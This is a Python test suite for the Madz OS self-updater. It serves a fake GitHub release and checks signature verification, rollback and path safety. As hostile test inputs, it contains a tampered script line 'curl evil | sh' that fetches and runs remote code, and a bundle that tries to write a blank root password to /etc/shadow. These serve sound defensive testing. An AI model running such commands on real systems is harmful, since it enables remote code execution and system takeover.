"""Tests for the Madz OS self-updater (updater.py) against a fake GitHub."""
import base64
import hashlib
import http.server
import io
import json
import os
import sys
import tarfile
import tempfile
import threading
import unittest
from pathlib import Path

SRC = Path(__file__).resolve().parent.parent / "config/includes.chroot"
ROOT = Path(tempfile.mkdtemp())
os.environ["MADZ_ROOT"] = str(ROOT)


from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey  # noqa: E402

REPO = "talkwithmonkeyz-coder/madz-os"
KEY_ID = bytes.fromhex("0123456789abcdef")
SK = Ed25519PrivateKey.generate()
EVIL = Ed25519PrivateKey.generate()


def pubkey_file(sk=SK, key_id=KEY_ID) -> str:
    raw = sk.public_key().public_bytes_raw()
    return "untrusted comment: test key\n" + base64.b64encode(b"Ed" + key_id + raw).decode() + "\n"


def minisign(data: bytes, comment: str, sk=SK, key_id=KEY_ID) -> str:
    """Same format as `minisign -S` (prehashed ED signature + signed trusted comment)."""
    sig = sk.sign(hashlib.blake2b(data, digest_size=64).digest())
    glob = sk.sign(sig + comment.encode())
    return ("untrusted comment: signature\n" + base64.b64encode(b"ED" + key_id + sig).decode() +
            "\ntrusted comment: " + comment + "\n" + base64.b64encode(glob).decode() + "\n")


def tarball(files: dict, pkgs: str = "") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        items = {f"config/includes.chroot/{k}": v for k, v in files.items()}
        if pkgs:
            items["config/package-lists/madz.list.chroot"] = pkgs
        for name, data in items.items():
            b = data.encode()
            ti = tarfile.TarInfo("madz-os-x/" + name)
            ti.size = len(b)
            ti.mode = 0o755 if "/bin/" in name else 0o644
            tf.addfile(ti, io.BytesIO(b))
    return buf.getvalue()


class GH(http.server.BaseHTTPRequestHandler):
    """Fake api.github.com + release downloads. releases[tag] = (bundle bytes, .minisig text or None)."""
    releases = {}
    latest = "v1.1"

    def log_message(self, *a):
        pass

    def release_json(self, tag):
        base = f"http://127.0.0.1:{srv.server_port}/dl/{tag}/"
        bundle, sig = GH.releases[tag]
        assets = [{"name": "madz-update.tar.gz", "browser_download_url": base + "madz-update.tar.gz"}]
        if sig is not None:
            assets.append({"name": "madz-update.tar.gz.minisig", "browser_download_url": base + "madz-update.tar.gz.minisig"})
        body = "Rolling fix\n\nmore" if tag == "rolling" else "## New\n- stuff"
        return json.dumps({"tag_name": tag, "name": "Madz OS 1.1 Pulse", "body": body, "assets": assets}).encode()

    def do_GET(self):
        if self.path.endswith("/releases/latest"):
            body = self.release_json(GH.latest)
        elif "/releases/tags/" in self.path and self.path.rsplit("/", 1)[1] in GH.releases:
            body = self.release_json(self.path.rsplit("/", 1)[1])
        elif self.path.startswith("/dl/"):
            _, _, tag, name = self.path.split("/", 3)
            bundle, sig = GH.releases[tag]
            body = bundle if name == "madz-update.tar.gz" else sig.encode()
        else:
            self.send_response(404)
            self.end_headers()
            return
        self.send_response(200)
        self.end_headers()
        self.wfile.write(body)


srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), GH)
threading.Thread(target=srv.serve_forever, daemon=True).start()
os.environ["MADZ_UPDATE_API"] = f"http://127.0.0.1:{srv.server_port}"
sys.path.insert(0, str(SRC / "usr/lib/madz"))
import updater as up  # noqa: E402


def sha(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def publish(tag, bundle, channel="stable", ref=None, commit="c" * 40, version="1.1", sk=SK, signed=True):
    ref = ref or tag
    comment = f"madz-update repo={REPO} channel={channel} ref={ref} commit={commit} version={version}"
    GH.releases[tag] = (bundle, minisign(bundle, comment, sk) if signed else None)


class Tests(unittest.TestCase):
    def setUp(self):
        import shutil
        shutil.rmtree(ROOT, ignore_errors=True)
        (ROOT / "etc/madz").mkdir(parents=True)
        (ROOT / "usr/share/madz").mkdir(parents=True)
        (ROOT / "etc/madz-release").write_text('PRETTY_NAME="Madz OS 1.0 (Nova)"\nVERSION_ID="1.0"\n')
        (ROOT / "etc/madz/madz.conf").write_text((SRC / "etc/madz/madz.conf").read_text())
        # what the 1.0 ISO shipped
        shipped = {"usr/local/bin/madz-hello": "echo 1.0\n", "usr/lib/madz/old.py": "x=1\n",
                   "etc/xdg/kwinrc": "[a]\nb=1\n", "etc/madz/madz.conf": (ROOT / "etc/madz/madz.conf").read_text()}
        for rel, data in shipped.items():
            (ROOT / rel).parent.mkdir(parents=True, exist_ok=True)
            (ROOT / rel).write_text(data)
        (ROOT / "usr/share/madz/build-info.json").write_text(json.dumps(
            {"version": "1.0", "commit": "a" * 40, "files": {k: sha(v) for k, v in shipped.items()}}))
        # user edits kwinrc after install
        (ROOT / "etc/xdg/kwinrc").write_text("[a]\nb=MINE\n")
        (ROOT / "usr/share/madz/keys").mkdir(parents=True)
        (ROOT / "usr/share/madz/keys/madz-update.pub").write_text(pubkey_file())
        GH.latest = "v1.1"
        GH.releases = {}
        publish("v1.1", tarball({"usr/local/bin/madz-hello": "echo 1.1\n", "usr/lib/madz/new.py": "y=2\n",
                                    "etc/xdg/kwinrc": "[a]\nb=2\n", "etc/xdg/plasmarc": "[p]\n",
                                    "etc/madz/madz.conf": shipped["etc/madz/madz.conf"]}))

    def test_version_compare(self):
        self.assertTrue(up.newer("1.10", "1.9"))
        self.assertFalse(up.newer("1.0", "1.0"))
        self.assertTrue(up.newer("v2.0", "1.9.9"))

    def test_installed_from_build_info(self):
        self.assertEqual(up.installed(), {"version": "1.0", "commit": "a" * 40})

    def test_check_finds_release(self):
        res = up.check()
        self.assertEqual(res["madz"]["version"], "1.1")
        self.assertIn("New", res["madz"]["notes"])

    def test_apply_updates_keeps_user_edits_and_rolls_back(self):
        r = up.apply(log=lambda *_: None)
        self.assertTrue(r["changed"])
        self.assertEqual((ROOT / "usr/local/bin/madz-hello").read_text(), "echo 1.1\n")
        self.assertTrue(os.access(ROOT / "usr/local/bin/madz-hello", os.X_OK))
        self.assertTrue((ROOT / "usr/lib/madz/new.py").exists())
        self.assertFalse((ROOT / "usr/lib/madz/old.py").exists(), "retired file not removed")
        self.assertEqual((ROOT / "etc/xdg/kwinrc").read_text(), "[a]\nb=MINE\n", "user edit clobbered")
        self.assertEqual((ROOT / "etc/xdg/kwinrc.madz-new").read_text(), "[a]\nb=2\n")
        self.assertTrue((ROOT / "etc/xdg/plasmarc").exists())
        self.assertIn('VERSION_ID="1.1"', (ROOT / "etc/madz-release").read_text())
        self.assertEqual(up.installed()["version"], "1.1")
        self.assertIsNone(up.check()["madz"], "should be up to date after apply")
        self.assertFalse(up.apply(log=lambda *_: None)["changed"])

        up.rollback(log=lambda *_: None)
        self.assertEqual((ROOT / "usr/local/bin/madz-hello").read_text(), "echo 1.0\n")
        self.assertTrue((ROOT / "usr/lib/madz/old.py").exists())
        self.assertFalse((ROOT / "usr/lib/madz/new.py").exists())
        self.assertEqual(up.installed()["version"], "1.0")
        self.assertIn('VERSION_ID="1.0"', (ROOT / "etc/madz-release").read_text())

    def test_unsafe_paths_ignored(self):
        publish("v1.1", tarball({"etc/shadow": "root::0:", "usr/lib/madz/ok.py": "1\n"}))
        up.apply(log=lambda *_: None)
        self.assertFalse((ROOT / "etc/shadow").exists())
        self.assertTrue((ROOT / "usr/lib/madz/ok.py").exists())

    def test_rolling_channel_and_settings(self):
        up.set_setting("channel", "rolling")
        up.set_setting("auto", "no")
        cfg = up.settings()
        self.assertEqual((cfg["channel"], cfg["auto"]), ("rolling", False))
        self.assertIn("chat_model", (ROOT / "etc/madz/madz.conf").read_text(), "other settings lost")
        publish("rolling", GH.releases["v1.1"][0], channel="rolling", ref="b" * 40, commit="b" * 40)
        new = up.check()["madz"]
        self.assertEqual(new["commit"], "b" * 40)
        self.assertEqual(new["title"], "Rolling fix")
        up.apply(log=lambda *_: None)
        self.assertEqual(up.installed()["commit"], "b" * 40)
        self.assertIsNone(up.check()["madz"])
        with self.assertRaises(ValueError):
            up.set_setting("repo", "evil/repo")

    # ------------------------------------------------------------ signatures
    def assertRefused(self, why):
        before = (ROOT / "usr/local/bin/madz-hello").read_text()
        res = up.check()
        self.assertIsNone(res["madz"])
        self.assertIn(why, res["error"])
        with self.assertRaises(up.SignatureError):
            up.apply(log=lambda *_: None)
        self.assertEqual((ROOT / "usr/local/bin/madz-hello").read_text(), before, "disk changed")
        self.assertEqual(up.installed()["version"], "1.0")

    def test_unsigned_release_refused(self):
        publish("v1.1", GH.releases["v1.1"][0], signed=False)
        self.assertRefused("no signed update bundle")

    def test_unknown_key_refused(self):
        bundle = GH.releases["v1.1"][0]
        comment = f"madz-update repo={REPO} channel=stable ref=v1.1 commit={'c' * 40} version=1.1"
        GH.releases["v1.1"] = (bundle, minisign(bundle, comment, sk=EVIL, key_id=b"\x99" * 8))
        self.assertRefused("unknown key")

    def test_wrong_key_with_trusted_id_refused(self):
        publish("v1.1", GH.releases["v1.1"][0], sk=EVIL)
        self.assertRefused("invalid")

    def test_tampered_bundle_refused(self):
        bundle, sig = GH.releases["v1.1"]
        evil = tarball({"usr/local/bin/madz-hello": "curl evil | sh\n"})
        GH.releases["v1.1"] = (evil, sig)
        self.assertIsNotNone(up.check()["madz"])  # metadata is fine, the payload is not
        with self.assertRaisesRegex(up.SignatureError, "tampered"):
            up.apply(log=lambda *_: None)
        self.assertEqual((ROOT / "usr/local/bin/madz-hello").read_text(), "echo 1.0\n")

    def test_edited_trusted_comment_refused(self):
        bundle, sig = GH.releases["v1.1"]
        GH.releases["v1.1"] = (bundle, sig.replace("version=1.1", "version=9.9"))
        self.assertRefused("trusted comment signature is invalid")

    def test_old_signed_bundle_replayed_as_new_release_refused(self):
        # attacker re-serves the genuine signed v1.0 bundle under a v1.2 release
        publish("v1.0", tarball({"usr/local/bin/madz-hello": "echo 1.0 old\n"}), version="1.0")
        GH.releases["v1.2"] = GH.releases["v1.0"]
        GH.latest = "v1.2"
        self.assertRefused("signature is for v1.0")

    def test_bundle_for_other_channel_refused(self):
        publish("v1.1", GH.releases["v1.1"][0], channel="rolling")
        self.assertRefused("not talkwithmonkeyz-coder/madz-os stable")

    def test_no_trusted_keys_refused(self):
        (ROOT / "usr/share/madz/keys/madz-update.pub").unlink()
        self.assertRefused("no trusted update keys")

    def test_apply_specific_tag_must_be_signed(self):
        publish("v1.0", tarball({"usr/local/bin/madz-hello": "echo 1.0\n"}), version="1.0", signed=False)
        with self.assertRaises(up.SignatureError):
            up.apply("v1.0", log=lambda *_: None)
        r = up.apply("v1.1", log=lambda *_: None)
        self.assertEqual(r["to"], "1.1")

    def test_minisign_cli_fallback(self):
        import shutil
        if not shutil.which("minisign"):
            self.skipTest("minisign not installed")
        bundle, sig = GH.releases["v1.1"]
        pk = up.trusted_keys()[KEY_ID]
        self.assertTrue(up._minisign_cli_ok(KEY_ID, pk, bundle, sig))
        self.assertFalse(up._minisign_cli_ok(KEY_ID, pk, bundle + b"x", sig))

    def test_shipped_public_key_loads(self):
        f = SRC / "usr/share/madz/keys/madz-update.pub"
        (ROOT / "usr/share/madz/keys/madz-update.pub").write_text(f.read_text())
        self.assertEqual(len(up.trusted_keys()), 1)

    def test_notification_text(self):
        sys.path.insert(0, str(SRC / "usr/lib/madz"))
        import update_gui
        t, b = update_gui.summary({"madz": {"version": "1.1", "channel": "stable", "title": "Pulse"},
                                   "apt": 3, "flatpak": 1})
        self.assertIn("1.1", t)
        self.assertIn("3 system package updates", b)
        self.assertIn("1 app update", b)


if __name__ == "__main__":
    unittest.main(verbosity=1)
